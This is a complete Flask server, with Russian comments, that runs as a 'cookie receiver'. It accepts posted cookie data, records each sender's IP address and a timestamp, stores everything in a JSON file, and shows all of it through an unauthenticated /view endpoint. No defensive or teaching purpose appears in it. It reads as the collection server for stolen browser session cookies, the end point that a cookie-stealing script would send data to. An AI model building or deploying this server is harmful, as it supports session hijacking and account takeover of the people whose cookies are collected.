from flask import Flask, request, jsonify
import json
import os
from datetime import datetime

app = Flask(__name__)

# Файл для хранения всех полученных данных
DATA_FILE = 'received_cookies.json'

# Инициализация файла-хранилища
if not os.path.exists(DATA_FILE):
    with open(DATA_FILE, 'w') as f:
        json.dump([], f)

@app.route('/', methods=['GET'])
def index():
    return jsonify({
        'status': 'ok',
        'message': 'Cookie receiver is running',
        'total_received': len(load_data())
    })

@app.route('/store', methods=['POST'])
def store():
    """Эндпоинт для приёма кук"""
    data = request.get_json()
    
    if not data:
        return jsonify({'error': 'No data provided'}), 400
    
    # Добавляем метаданные
    record = {
        'timestamp': datetime.now().isoformat(),
        'source_ip': request.remote_addr,
        'data': data
    }
    
    # Сохраняем
    all_data = load_data()
    all_data.append(record)
    save_data(all_data)
    
    print(f"[+] Received cookies from {request.remote_addr}, total: {len(all_data)}")
    return jsonify({'status': 'ok', 'total': len(all_data)})

@app.route('/view', methods=['GET'])
def view():
    """Просмотр всех полученных кук (для вашего ПК)"""
    return jsonify(load_data())

@app.route('/clear', methods=['POST'])
def clear():
    """Очистка хранилища (по паролю)"""
    password = request.args.get('password')
    if password != 'your_secret_password':
        return jsonify({'error': 'Unauthorized'}), 403
    save_data([])
    return jsonify({'status': 'cleared'})

def load_data():
    with open(DATA_FILE, 'r') as f:
        return json.load(f)

def save_data(data):
    with open(DATA_FILE, 'w') as f:
        json.dump(data, f, indent=2)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)